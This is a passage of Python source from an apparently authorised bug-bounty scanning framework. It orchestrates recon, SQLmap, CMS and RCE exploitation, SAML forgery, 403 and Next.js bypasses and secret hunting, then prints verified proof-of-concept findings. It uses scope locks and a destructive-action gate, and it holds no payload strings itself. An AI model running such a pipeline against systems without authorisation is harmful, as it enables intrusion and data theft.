        for d in domains:
            recon_dir = _resolve_recon_dir(d)
            session_id = _active_recon_session_id(d)
            subs_file = os.path.join(recon_dir, "subdomains", "all.txt")
            live_file = os.path.join(recon_dir, "live", "urls.txt")
            crit_file = os.path.join(recon_dir, "priority", "critical_hosts.txt")
            high_file = os.path.join(recon_dir, "priority", "high_hosts.txt")
            js_file   = os.path.join(recon_dir, "js", "jsluice_secrets.txt")
            subs = sum(1 for _ in open(subs_file)) if os.path.exists(subs_file) else 0
            live = sum(1 for _ in open(live_file)) if os.path.exists(live_file) else 0
            crit = sum(1 for _ in open(crit_file)) if os.path.exists(crit_file) else 0
            high = sum(1 for _ in open(high_file)) if os.path.exists(high_file) else 0
            js   = sum(1 for _ in open(js_file))   if os.path.exists(js_file)   else 0
            crit_col = f"{MAGENTA}{BOLD}P-CRIT-HOSTS={crit}{NC}" if crit else "P-CRIT-HOSTS=0"
            high_col = f"{YELLOW}P-HIGH-HOSTS={high}{NC}" if high else "P-HIGH-HOSTS=0"
            js_col   = f"{CYAN}JS={js}{NC}" if js else "JS=0"
            session_suffix = f" [{session_id}]" if session_id else ""
            print(f"    {BOLD}{d}{NC}{session_suffix}: {subs} subs | {live} live | {crit_col} {high_col} {js_col}")

    if os.path.isdir(FINDINGS_DIR):
        for d in os.listdir(FINDINGS_DIR):
            findings_dir = _resolve_findings_dir(d)
            summary = os.path.join(findings_dir, "summary.txt")
            if os.path.exists(summary):
                content = open(summary).read()
                parts   = content.split("TOTAL FINDINGS:")
                if len(parts) > 1:
                    total = parts[1].strip().split("\n")[0].strip()
                    print(f"    {d}: {total} findings")

    if os.path.isdir(REPORTS_DIR):
        print(f"\n  Reports:")
        for d in os.listdir(REPORTS_DIR):
                rdir = _resolve_reports_dir(d)
                if os.path.isdir(rdir):
                    rpts = [f for f in os.listdir(rdir)
                        if f.endswith(".md") and f != "SUMMARY.md"]
                    print(f"    {d}: {len(rpts)} reports")

    print(f"\n{'='*60}\n")


# ── Hunt single target ─────────────────────────────────────────────────────────
def hunt_target(
    domain: str,
    quick: bool = False,
    resume: bool = False,
    resume_session_id: str | None = None,
    recon_only: bool = False,
    scan_only: bool = False,
    cve_hunt: bool = False,
    zero_day: bool = False,
    prioritize_only: bool = False,
    batch_size: int = 10,
    # New phase flags
    js_scan: bool = False,
    param_discover: bool = False,
    api_fuzz: bool = False,
    secret_hunt: bool = False,
    cors_check: bool = False,
    cms_exploit: bool = False,
    rce_scan: bool = False,
    sqlmap_scan: bool = False,
    jwt_audit: bool = False,
    post_param_discover: bool = False,
    cookie: str = "",
    skip_items: set[str] | None = None,
    full: bool = False,
    skip_scan: bool = False,
    scope_lock: bool = False,
    max_urls: int = 0,
    targets_file: str | None = None,
    browser_scan: bool = False,
    browser_headed: bool = False,
    browser_model: str | None = None,
    browser_unsafe: bool = False,
    allow_destructive: bool = False,
    initial_coverage: list[dict[str, str]] | None = None,
    enable_ai: bool = True,
) -> dict:
    skip_items = skip_items or set()
    result = {
        "domain":            domain,
        "success":           True,
        "recon":             False,
        "scan":              False,
        "reports":           0,
        "js_analysis":       False,
        "param_discovery":   False,
        "post_params":       False,
        "api_fuzz":          False,
        "secret_hunt":       False,
        "cors":              False,
        "cms_exploit":       False,
        "rce_scan":          False,
        "sqlmap":            False,
        "jwt_audit":         False,
        "browser_scan":      False,
        # v9.24 — tri-state phase status (ran / skipped / error) so the dashboard
        # no longer marks skipped/no-op/errored phases with ✓. Keyed by phase.
        "phase_status":      {},
        "session_id":        None,
        "recon_dir":         "",
        "findings_dir":      "",
        "report_dir":        "",
    }
    if not _is_safe_target(domain):
        log("err", f"Invalid or unsafe target: {domain!r}")
        result["success"] = False
        return result
    _reset_degraded()  # per-target reset of the degraded-capability accumulator
    for gap in initial_coverage or []:
        _mark_degraded(gap["tool"], gap["reason"])

    # v9.24 audit-fix (finding K): install-time readiness gaps (tool present on
    # PATH but missing its config / key / wordlist — e.g. git-hound with no
    # config.yml) were only logged at startup and never reached coverage.json,
    # so the reporter's coverage chapter missed "present but broken" gaps. Seed
    # them into the degraded accumulator AFTER the per-target reset so they are
    # persisted by write_coverage_json below alongside run-time degradations.
    try:
        for _gap in check_tool_readiness():
            _mark_degraded(_gap["tool"], _gap["reason"])
    except Exception:
        pass  # readiness probing is best-effort; never block the hunt

    explicit_phase_selection = any((
        js_scan, param_discover, api_fuzz, secret_hunt, cors_check,
        cms_exploit, rce_scan, sqlmap_scan, jwt_audit, cve_hunt, zero_day,
        post_param_discover, browser_scan,
    ))
    selected_only_mode = explicit_phase_selection and not full and not (recon_only or scan_only or prioritize_only)

    # --full enables all phases; default mode stays focused on higher-yield RCE/SQLi work.
    if full:
        js_scan = param_discover = api_fuzz = secret_hunt = cors_check = True
        cve_hunt = cms_exploit = rce_scan = sqlmap_scan = jwt_audit = True
        post_param_discover = browser_scan = True
    elif not any((
        js_scan, param_discover, api_fuzz, secret_hunt, cors_check,
        cms_exploit, rce_scan, sqlmap_scan, jwt_audit, cve_hunt, zero_day,
        post_param_discover, browser_scan,
    )) and not (recon_only or scan_only or prioritize_only):
        cms_exploit = True
        rce_scan = True
        sqlmap_scan = True
        log("info", "Default focused profile: prioritising CMS/RCE/SQLi checks. Use --full for the complete checklist.")
    elif selected_only_mode:
        log("info", "Targeted phase mode: running only the requested phases and skipping automatic scan/report extras.")

    if sqlmap_scan and not post_param_discover and not skip_has(skip_items, "post_params"):
        post_param_discover = True
        log("info", "Auto-enabling POST parameter discovery before SQLmap (lightpanda + arjun).")

    if resume or resume_session_id:
        requested_session_id = resume_session_id or "latest"
        active_session_id, active_recon_dir = _activate_recon_session(
            domain,
            requested_session_id=requested_session_id,
            create=False,
        )
        if not active_recon_dir:
            log("err", f"No recon session found for {domain} to resume")
            result["success"] = False
            return result
        result["session_id"] = active_session_id
        result["recon_dir"] = active_recon_dir
        result["findings_dir"] = _resolve_findings_dir(domain, session_id=active_session_id, create=True)
        result["report_dir"] = _resolve_reports_dir(domain, session_id=active_session_id, create=True)
        log("info", f"Using recon session: {active_session_id or 'legacy'} → {active_recon_dir}")

    if prioritize_only:
        if skip_has(skip_items, "prioritize"):
            log("info", f"Skipping prioritization for {domain} (--skip prioritize)")
        else:
            result["recon"] = run_prioritize(domain)
        return result

    # ── Phase 1: Recon ──────────────────────────────────────────────────────
    should_run_recon = (
        not scan_only
        and not skip_has(skip_items, "recon")
        and (not selected_only_mode or not (resume or resume_session_id))
    )
    if should_run_recon:
        result["recon"] = run_recon(
            domain,
            quick=quick,
            full=full,
            batch_size=batch_size,
            resume=resume,
            session_id=resume_session_id,
            scope_lock=scope_lock,
            max_urls=max_urls,
            targets_file=targets_file,
        )
        # Brain: post-recon hook — analyze data AND generate targeted scan plan
        recon_dir = _resolve_recon_dir(domain, session_id=resume_session_id)
        result["session_id"] = _active_recon_session_id(domain)
        result["recon_dir"] = recon_dir
        result["findings_dir"] = _resolve_findings_dir(domain, session_id=result["session_id"], create=True)
        result["report_dir"] = _resolve_reports_dir(domain, session_id=result["session_id"], create=True)
        findings_dir_early = result["findings_dir"]
        if not result["recon"]:
            _mark_degraded("recon", "recon failed — downstream phases not started")
            result["success"] = False
            result["assessment_status"] = "inconclusive"
            result["phase_status"]["recon"] = PHASE_STATUS_FAILED
            phase_manifest.record_phase(findings_dir_early, "RECON", exit_code=1)
            _finalize_assessment(result, findings_dir_early)
            return result
        if _brain and _brain.enabled and os.path.isdir(recon_dir) and not selected_only_mode:
            log("info", "Brain: post-recon hook (analyze + scan plan)...")
            _brain.post_recon_hook(recon_dir, findings_dir_early)

        if _SEED_URLS:
            _allowed_seeds, _rejected_seeds = _scope_seed_urls(
                _SEED_URLS,
                domain,
                scope_lock=scope_lock,
                targets_file=targets_file,
            )
            _seed_counts = _seed_urls_into_recon_corpus(recon_dir, _allowed_seeds)
            log(
                "ok",
                "--seed-urls: "
                f"{len(_allowed_seeds)} in-scope route(s) added to the canonical recon corpus",
            )
            if _rejected_seeds:
                _mark_degraded(
                    "seed_urls_scope",
                    f"rejected {len(_rejected_seeds)} off-scope seed URL(s)",
                )
                log("warn", f"--seed-urls: rejected {len(_rejected_seeds)} off-scope route(s)")
            if _seed_counts:
                log(
                    "info",
                    "--seed-urls writes: "
                    + ", ".join(f"{name}={count}" for name, count in _seed_counts.items()),
                )
    elif not scan_only:
        if selected_only_mode and (resume or resume_session_id):
            log("info", f"Targeted phase mode: reusing existing recon for {domain}")
        else:
            log("info", f"Skipping recon for {domain} (--skip recon)")

    if scope_lock or targets_file:
        recon_dir = result.get("recon_dir") or _resolve_recon_dir(domain, session_id=resume_session_id)
        try:
            _restrict_session_scope(domain, recon_dir, targets_file=targets_file)
            result["recon_dir"] = recon_dir
        except (OSError, ValueError) as exc:
            _mark_degraded("scope", f"exact-scope authority unavailable: {exc}")
            log("err", f"Exact scope could not be enforced — downstream phases not started: {exc}")
            result["success"] = False
            result["assessment_status"] = "inconclusive"
            return result

    if recon_only:
        return result

    # ── Whitebox: enrich live-host list with cloud-discovered assets ────────
    _recon_dir = result.get("recon_dir", "")
    if _recon_dir:
        import os as _os
        _live_urls_file = _os.path.join(_recon_dir, "live", "urls.txt")
        _extra_hosts = _enrich_targets_with_whitebox_asset_feed([], _recon_dir, target_domain=domain)
        if scope_lock or targets_file:
            allowed = _exact_allowed_hosts(domain, _recon_dir)
            _extra_hosts = [host for host in _extra_hosts
                            if _url_in_exact_allowed_hosts(host if host.startswith("http") else f"https://{host}", allowed)]
        if _extra_hosts:
            try:
                _os.makedirs(_os.path.dirname(_live_urls_file), exist_ok=True)
                _existing = set(open(_live_urls_file).read().splitlines()) if _os.path.isfile(_live_urls_file) else set()
                with open(_live_urls_file, "a") as _lf:
                    for _h in _extra_hosts:
                        _url = _h if _h.startswith("http") else f"https://{_h}"
                        if _url not in _existing:
                            _lf.write(_url + "\n")
                            _existing.add(_url)
                log("info", f"[whitebox] Appended {len(_extra_hosts)} cloud-discovered host(s) to live URL list")
            except Exception as _wb_err:
                pass  # Whitebox enrichment is optional

    # Discovery must precede its consumers: merge late scoped HTML/JS inputs
    # before JS, parameter and form discovery read the canonical corpus.
    if api_fuzz and not quick and not skip_has(skip_items, "api_fuzz"):
        result["api_fuzz"] = run_api_fuzz(domain)

    # ── Phase 2: JS Analysis (new) ─────────────────────────────────────────
    if js_scan and not skip_has(skip_items, "js_analysis"):
        result["js_analysis"] = run_js_analysis(domain)
        if result["js_analysis"]:
            _consume_api_discovery(domain, "js_analysis")

    # ── Phase 3: Secret Hunt (new) ─────────────────────────────────────────
    if secret_hunt and not skip_has(skip_items, "secret_hunt"):
        result["secret_hunt"] = run_secret_hunt(domain)

    # ── Phase 4: Parameter Discovery (new) ────────────────────────────────
    if param_discover and not skip_has(skip_items, "param_discovery"):
        result["param_discovery"] = run_param_discovery(domain)
        if result["param_discovery"]:
            _consume_api_discovery(domain, "param_discovery")

    # ── Phase 6: CORS Check (new) ──────────────────────────────────────────
    if cors_check and not skip_has(skip_items, "cors"):
        result["cors"] = run_cors_check(domain)

    # ── Phase 7: Vuln Scan ─────────────────────────────────────────────────
    should_run_vuln_scan = scan_only or full or (not selected_only_mode and not recon_only)
    if not should_run_vuln_scan:
        log("info", f"Skipping vuln scan for {domain} (not requested in targeted phase mode)")
    elif skip_scan or skip_has(skip_items, "scan", "vuln_scan"):
        log("info", f"Skipping vuln scan for {domain} (already covered by autonomous session)")
    else:
        result["scan"] = run_vuln_scan(
            domain,
            quick=quick,
            skip_items=skip_items,
            full=full,
            allow_destructive=allow_destructive,
        )
        if result["scan"]:
            _consume_api_discovery(domain, "scan")

    # ── Phase 7.6: Calibrated 401/403 bypass audit (nomore403) ─────────────
    # Honours the same skip predicate as the vuln scan (active requests). No-ops
    # when recon surfaced no in-scope 401/403 URLs. Writes reporter-suppressed leads.
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "auth_bypass"):
        try:
            result["auth_bypass"] = run_auth_bypass(domain)
        except Exception as _ab_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"403 bypass phase errored: {_ab_err}")
            result["auth_bypass"] = False

    # ── Phase 7.7: nuclei -dast fuzzing (OPT-IN via NUCLEI_DAST=1) ─────────
    # Active parameter fuzzing — slower + noisier, so off unless explicitly enabled.
    if os.environ.get("NUCLEI_DAST") == "1" and should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "nuclei_dast"):
        try:
            result["nuclei_dast"] = run_nuclei_dast(domain)
        except Exception as _nd_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"nuclei -dast phase errored: {_nd_err}")
            result["nuclei_dast"] = False

    # ── Phase 7.8: XXE hunt (content-type swap + upload vector + blind OOB) ─
    # Honours the same skip predicate as the vuln scan (active requests).
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "xxe_hunt"):
        try:
            result["xxe_hunt"] = run_xxe_hunt(domain)
        except Exception as _xxe_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"XXE hunt phase errored: {_xxe_err}")
            result["xxe_hunt"] = False

    # ── Phase 7.9: Open redirect hunt (generic parametric fuzzing) ──────────
    # Honours the same skip predicate as the vuln scan (active requests).
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "open_redirect_hunt"):
        try:
            result["open_redirect_hunt"] = run_open_redirect_hunt(domain)
        except Exception as _or_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"Open redirect hunt phase errored: {_or_err}")
            result["open_redirect_hunt"] = False

    # ── Phase 7.10: SAML XSW1-8 forgery (needs an operator-captured assertion) ─
    # Honours the same skip predicate as the vuln scan (active requests). No-ops
    # when scanner.sh Check 7 hasn't discovered a SAML ACS endpoint yet.
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "saml_xsw"):
        try:
            result["saml_xsw"] = run_saml_xsw(domain)
        except Exception as _sx_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"SAML XSW phase errored: {_sx_err}")
            result["saml_xsw"] = False

    # ── Phase 7.11: Spring Boot actuator probe (SpEL oracle + Jolokia + env) ─
    # Honours the same skip predicate as the vuln scan (active requests).
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "actuator_probe"):
        try:
            result["actuator_probe"] = run_actuator_probe(domain)
        except Exception as _ap_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"Actuator probe phase errored: {_ap_err}")
            result["actuator_probe"] = False

    # ── Phase 7.12: LDAP injection (RFC 4515 fuzz + blind oracle) ───────────
    # Honours the same skip predicate as the vuln scan (active requests). Gated
    # internally on the stack fingerprint suggesting LDAP-backed auth.
    if should_run_vuln_scan and not skip_scan \
            and not skip_has(skip_items, "scan", "vuln_scan", "ldap_injection"):
        try:
            result["ldap_injection"] = run_ldap_injection(domain)
        except Exception as _li_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"LDAP injection phase errored: {_li_err}")
            result["ldap_injection"] = False

    # ── Phase 7.5: Next.js CVE-2025-29927 middleware bypass (v9.x) ─────────
    # Cheap (~one HTTP round-trip per protected route per Next.js host).
    # Skips automatically when httpx didn't fingerprint any Next.js hosts.
    if not skip_has(skip_items, "nextjs_bypass"):
        try:
            result["nextjs_bypass"] = run_nextjs_bypass(domain)
        except Exception as _nx_err:  # noqa: BLE001 — keep pipeline resilient
            log("warn", f"Next.js bypass phase errored: {_nx_err}")
            result["nextjs_bypass"] = False

    # ── Phase 8: CMS Exploit (Drupal / WordPress) ──────────────────────────
    if cms_exploit and not skip_has(skip_items, "cms_exploit"):
        result["cms_exploit"] = run_cms_exploit(domain, allow_destructive=allow_destructive)

    # ── Phase 8.5: RCE Scan (Log4Shell + Tomcat PUT + JBoss) ───────────────
    if rce_scan and not skip_has(skip_items, "rce_scan"):
        result["rce_scan"] = run_rce_scan(domain, allow_destructive=allow_destructive)

    # ── Phase 8.7: Email Authentication Audit (v7.2.0) ─────────────────────
    # Runs alongside web scans — SPF/DMARC/DKIM/MTA-STS/BIMI/DNSSEC posture.
    # Disabled for IP/CIDR hunts automatically. Cheap (~20s per domain).
    if not skip_has(skip_items, "email_audit"):
        result["email_audit"] = run_email_audit(domain)

    # ── Phase 9: POST parameter discovery + sqlmap POST ─────────────────────
    post_discovery_attempted = False
    if post_param_discover and not skip_has(skip_items, "post_params"):
        post_discovery_attempted = True
        result["post_params"] = run_post_param_discovery(domain, cookies=cookie, scope_lock=scope_lock)

    # ── Phase 9b: sqlmap targeted (GET params) ───────────────────────────────
    if sqlmap_scan and not skip_has(skip_items, "sqlmap"):
        result["sqlmap"] = run_sqlmap_targeted(
            domain, cookies=cookie,
            allow_post_preflight=not (
                post_discovery_attempted or skip_has(skip_items, "post_params")
            ),
        )

    # ── Phase 10: JWT Audit ────────────────────────────────────────────────
    if jwt_audit and not skip_has(skip_items, "jwt_audit"):
        result["jwt_audit"] = run_jwt_audit(domain)

    # ── Phase 11: Browser Scan (real-browser validation) ───────────────────
    findings_dir_early = (
        result.get("findings_dir")
        or _resolve_findings_dir(domain, session_id=result.get("session_id"), create=True)
    )
    if browser_scan and not skip_has(skip_items, "browser_scan", "browser"):
        result["browser_scan"] = run_browser_scan(
            domain,
            findings_dir=findings_dir_early,
            headed=browser_headed,
            model_override=browser_model,
            session_id=result.get("session_id"),
            allow_unsafe=browser_unsafe,
            scope_lock=scope_lock,
            enable_ai=enable_ai,
        )

    # ── Phase 11: CVE Hunt ─────────────────────────────────────────────────
    # Run CVE Hunt + Zero-day Fuzzer BEFORE the brain post-scan hook so its
    # chain-building, exploit attempts, and H1 report triage over the COMPLETE
    # findings set (including findings/cves/ and findings/zero_day/) rather than
    # an incomplete one. (The autonomous path already orders these correctly.)
    if cve_hunt and not skip_has(skip_items, "cve_hunt"):
        run_cve_hunt(domain)

    # ── Phase 12: Zero-day Fuzzer ───────────────────────────────────────────
    if zero_day and not skip_has(skip_items, "zero_day"):
        log("warn", "Zero-day fuzzer — results require manual verification")
        run_fuzzer(domain, deep=not quick)

    # Brain: post-scan hook — interpret + chains + triage + exploit + report
    findings_dir = result.get("findings_dir") or _resolve_findings_dir(domain, session_id=result.get("session_id"), create=True)
    recon_dir = result.get("recon_dir") or _resolve_recon_dir(domain, session_id=resume_session_id)
    result["session_id"] = result.get("session_id") or _active_recon_session_id(domain)
    result["recon_dir"] = recon_dir
    result["findings_dir"] = findings_dir
    result["report_dir"] = result.get("report_dir") or _resolve_reports_dir(domain, session_id=result["session_id"], create=True)
    if _brain and _brain.enabled and os.path.isdir(findings_dir) and not selected_only_mode:
        log("info", "Brain: post-scan hook (triage + exploit + report)...")
        _brain.post_scan_hook(findings_dir, recon_dir)

    # ── v9.24: tri-state phase status + coverage.json ───────────────────────
    # Derive ran/skipped/error per phase so the dashboard stops marking
    # skipped/no-op/errored phases with ✓. A phase is "error" when a degraded
    # capability was recorded for one of its tools during this run.
    _phase_requested = {
        "recon":           should_run_recon,
        "js_analysis":     js_scan and not skip_has(skip_items, "js_analysis"),
        "secret_hunt":     secret_hunt and not skip_has(skip_items, "secret_hunt"),
        "param_discovery": param_discover and not skip_has(skip_items, "param_discovery"),
        "post_params":     post_param_discover and not skip_has(skip_items, "post_params"),
        "api_fuzz":        api_fuzz and not quick and not skip_has(skip_items, "api_fuzz"),
        "cors":            cors_check and not skip_has(skip_items, "cors"),
        "scan":            should_run_vuln_scan and not (skip_scan or skip_has(skip_items, "scan", "vuln_scan")),
        # mirror the Phase 7.6 / 7.7 orchestration gates so the dashboard can show
        # ran/skipped/errored for the new active phases.
        "auth_bypass":     should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "auth_bypass"),
        "nuclei_dast":     os.environ.get("NUCLEI_DAST") == "1" and should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "nuclei_dast"),
        # Phase 7.8-7.12: mirror the exact `if` guard used at each new phase's
        # call site above so the dashboard's ran/skipped/errored status matches
        # reality for these new active phases.
        "xxe_hunt":          should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "xxe_hunt"),
        "open_redirect_hunt": should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "open_redirect_hunt"),
        "saml_xsw":          should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "saml_xsw"),
        "actuator_probe":    should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "actuator_probe"),
        "ldap_injection":    should_run_vuln_scan and not skip_scan and not skip_has(skip_items, "scan", "vuln_scan", "ldap_injection"),
        "cms_exploit":     cms_exploit and not skip_has(skip_items, "cms_exploit"),
        "rce_scan":        rce_scan and not skip_has(skip_items, "rce_scan"),
        "sqlmap":          sqlmap_scan and not skip_has(skip_items, "sqlmap"),
        "jwt_audit":       jwt_audit and not skip_has(skip_items, "jwt_audit"),
        "browser_scan":    browser_scan and not skip_has(skip_items, "browser_scan", "browser"),
    }
    # v9.24 audit-fix (finding A): persist per-phase "requested" flags so the
    # dashboard can DISPLAY a requested phase that ended up skipped/errored
    # (a requested browser phase that produced nothing must not be hidden).
    result["phase_requested"] = {k: bool(v) for k, v in _phase_requested.items()}
    _finalize_assessment(result, findings_dir)

    # ── Phase 13: Reports ───────────────────────────────────────────────────
    if selected_only_mode:
        log("info", f"Skipping automatic report generation for {domain} (targeted phase mode)")
    elif not skip_has(skip_items, "reports"):
        result["reports"] = generate_reports(domain)
        _finalize_assessment(result, findings_dir)

    # (Report writing is handled inside post_scan_hook above)

    return result


# ── Dashboard ──────────────────────────────────────────────────────────────────
def print_dashboard(results: list) -> None:
    print(f"\n{BOLD}{'='*65}{NC}")
    print(f"{BOLD}  HUNT COMPLETE — v4 Summary{NC}")
    print(f"{BOLD}{'='*65}{NC}\n")
    print(f"  Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")

    total_reports = 0
    for r in results:
        if r.get("assessment_status") == "inconclusive":
            status = f"{YELLOW}INCONCLUSIVE{NC}"
        else:
            status = f"{GREEN}OK{NC}" if r["success"] else f"{RED}FAIL{NC}"
        print(f"  [{status}] {BOLD}{r['domain']}{NC}")
        phases = []
        pstatus = r.get("phase_status") or {}
        preq = r.get("phase_requested") or {}
        # (result-key, label, color) — order preserved for display.
        _phase_specs = [
            ("recon",           "Recon",   GREEN),
            ("js_analysis",     "JS",      CYAN),
            ("secret_hunt",     "Secrets", MAGENTA),
            ("param_discovery", "Params",  BLUE),
            ("post_params",     "POST",    BLUE),
            ("api_fuzz",        "API",     YELLOW),
            ("cors",            "CORS",    CYAN),
            ("scan",            "Scan",    GREEN),
            ("cms_exploit",     "CMS",     RED),
            ("rce_scan",        "RCE",     RED),
            ("sqlmap",          "SQLi",    RED),
            ("jwt_audit",       "JWT",     YELLOW),
            ("browser_scan",    "Browser", CYAN),
        ]
        for key, label, color in _phase_specs:
            if key in pstatus:
                st = pstatus[key]
                # v9.24 — show ∅ skipped / ✗ errored / ✓ ran-with-result.
                # Hide phases that were never requested (∅ + not run) to keep
                # the line readable; surface ✗ errors and ✓ successes.
                # finding A: a *requested* phase that ended up skipped (returned
                # falsy with no result) must STILL be shown — a total browser
                # failure that fell through to SKIPPED was previously hidden,
                # printing a silent [OK]. Only hide phases that were not requested.
                if (st == PHASE_STATUS_SKIPPED and not r.get(key)
                        and not preq.get(key)):
                    continue
                glyph = phase_status_glyph(st)
                gcol = RED if st == PHASE_STATUS_ERROR else color
                phases.append(f"{gcol}{label}{glyph}{NC}")
            elif r.get(key):
                # Legacy fallback (callers that don't populate phase_status).
                phases.append(f"{color}{label}✓{NC}")
        if phases:
            print(f"       Phases : {' | '.join(phases)}")
        print(f"       Reports: {r.get('reports', 0)}")
        if r.get("session_id"):
            print(f"       Session ID: {r['session_id'] or 'legacy'}")
        if r.get("autonomous_plan"):
            print(f"       Auto   : {', '.join(r['autonomous_plan'])}")
        if r.get("autonomous_session"):
            print(f"       Session: {r['autonomous_session']}")

        recon_dir = r.get("recon_dir") or ""
        crit_file = os.path.join(recon_dir, "priority", "critical_hosts.txt") if recon_dir else ""
        high_file = os.path.join(recon_dir, "priority", "high_hosts.txt") if recon_dir else ""
        if crit_file and os.path.exists(crit_file):
            crit = sum(1 for _ in open(crit_file))
            high = sum(1 for _ in open(high_file)) if os.path.exists(high_file) else 0
            if crit:
                print(f"       {MAGENTA}{BOLD}CRITICAL CVE hosts: {crit}{NC}")
            if high:
                print(f"       {YELLOW}HIGH CVE hosts: {high}{NC}")

        total_reports += r.get("reports", 0)

    print(f"\n  Total reports: {total_reports}")
    print(f"  Reports dir  : {REPORTS_DIR}/")

    # ── NEW: Blackhat Presentation Ready Summary ─────────────────────────────
    verified_sqli = []
    verified_rce  = []
    for r in results:
        fdir = r.get("findings_dir")
        if not fdir: continue
        
        # Check for verified SQLi
        sqli_f = os.path.join(fdir, "sqli", "timebased_candidates.txt")
        if os.path.isfile(sqli_f):
            for line in open(sqli_f):
                if "SQLI-POC-VERIFIED" in line:
                    verified_sqli.append(line.strip())
        
        # Check for verified RCE
        rce_f = os.path.join(fdir, "upload", "verified_rce_pocs.txt")
        if os.path.isfile(rce_f):
            for line in open(rce_f):
                if "[RCE-POC]" in line:
                    verified_rce.append(line.strip())

    if verified_sqli or verified_rce:
        print(f"\n{MAGENTA}{BOLD}{'='*65}{NC}")
        print(f"{MAGENTA}{BOLD}  CRITICAL VERIFIED FINDINGS — Presentation Ready{NC}")
        print(f"{MAGENTA}{BOLD}{'='*65}{NC}")
        
        if verified_rce:
            print(f"\n  {RED}{BOLD}[Verified RCE (Code Execution)]{NC}")
            for poc in verified_rce:
                u = poc.split("] ")[1] if "] " in poc else poc
                print(f"  → {BOLD}{u}{NC}")
                
        if verified_sqli:
            print(f"\n  {RED}{BOLD}[Verified SQL Injection (Linear Scaling)]{NC}")
            for poc in verified_sqli:
                u = poc.split("url=")[1] if "url=" in poc else poc
                print(f"  → {BOLD}{u}{NC}")
        print(f"\n{MAGENTA}{'='*65}{NC}\n")

    if total_reports > 0:
        print(f"\n  {YELLOW}Next steps:{NC}")
        print("  1. Review reports in reports/ — validate before submitting")
        print("  2. Check JS secrets → hunt for exposed API keys, OAuth secrets")
        print("  3. Use OOB token (--oob-setup) for blind SQLi / SSRF / XXE")
        print("  4. Manually verify IDOR candidates (need 2 accounts)")
        print("  5. Run 7-Question Gate on each finding: --triage \"finding...\"")
        print("  6. Generate report: python3 reporter.py <findings_dir>")

    if _brain and _brain.enabled:
        print(f"\n  {MAGENTA}{BOLD}Brain analysis:{NC}")
        for r in results:
            recon_dir = r.get("recon_dir") or ""
            rd = os.path.join(recon_dir, "brain") if recon_dir else ""
            findings_dir = r.get("findings_dir") or _resolve_findings_dir(r["domain"], session_id=r.get("session_id"))
            fd = os.path.join(findings_dir, "brain")
            for d in (rd, fd):
                if os.path.isdir(d):
                    for f in sorted(os.listdir(d)):
                        if f.endswith(".md"):
                            print(f"    {d}/{f}")

    print(f"\n{'='*65}\n")


# ── CLI ────────────────────────────────────────────────────────────────────────
def _verify_authenticated(target: str, cookie: str, *, exact_hosts=None) -> tuple[bool, str, str]:
    """Pre-flight a --cookie session BEFORE the scan: confirm it is actually authenticated,
    and capture any load-balancer stickiness cookie.

    A bad / expired / wrong cookie otherwise scans the UNAUTHENTICATED surface and reports a
    false-negative "0 findings" for the whole protected app — and behind an AWS ALB without
    session stickiness, even a valid login round-robins to a backend that doesn't know the
    session. Returns (authenticated, reason, extra_cookies_to_append).
    CONSERVATIVE: declares NOT-authenticated only on STRONG signals (401/403, a login FORM, or
    a redirect to a login URL) so it never blocks a legitimate authenticated scan.
    """
    if not cookie:
        return True, "no --cookie (unauthenticated scan)", ""
    t = str(target).strip()
    url = t if "://" in t else f"https://{t}"           # 'httpbin.org' is NOT pre-schemed
    try:
        import requests as _rq
        try:
            _rq.packages.urllib3.disable_warnings()
        except Exception:
            pass
        if exact_hosts is not None:
            from scoped_http import get as scoped_get, ScopeError
            try:
                r = scoped_get(url, exact_hosts, timeout=15,
                               headers={"User-Agent": "Mozilla/5.0", "Cookie": cookie})
            except ScopeError as exc:
                return False, str(exc), ""
        else:
            r = _rq.get(url, headers={"User-Agent": "Mozilla/5.0", "Cookie": cookie},
                        verify=False, timeout=15, allow_redirects=True)
        # ── Stickiness: harvest from the WHOLE redirect chain (ALB sets it on the 302),
        # upsert by name (no AWSALB=old; AWSALB=new dupes), reject header-splitting bytes.
        _STICK = ("AWSALB", "AWSALBCORS", "AWSELB", "ARRAffinity", "ARRAffinitySameSite")
        _seen: dict = {}
        for _resp in list(getattr(r, "history", []) or []) + [r]:
            for _c in _resp.cookies:
                if _c.name in _STICK and _c.value and not any(b in _c.value for b in "\r\n;"):
                    _seen[_c.name] = _c.value
        extra = "; ".join(f"{k}={v}" for k, v in _seen.items())
        low = (r.text or "")[:300000].lower()
        ctype = (r.headers.get("Content-Type", "") or "").lower()
        chain = " ".join([(_h.url or "") for _h in (getattr(r, "history", []) or [])]
                         + [getattr(r, "url", "") or ""]).lower()
        # ── Unauthenticated signals (any ONE = not logged in) ──
        if r.status_code in (401, 403):
            return False, f"protected page returned HTTP {r.status_code}", extra
        if r.headers.get("WWW-Authenticate"):
            return False, "WWW-Authenticate challenge (not authenticated)", extra
        if "json" in ctype and any(s in low for s in (
                '"unauthorized"', '"authenticated":false', '"loggedin":false',
                '"isauthenticated":false', '"error":"unauth', '"code":401', '"status":401')):
            return False, "API returned an unauthenticated JSON response", extra
        # redirected THROUGH a login / IdP / SSO URL anywhere in the chain
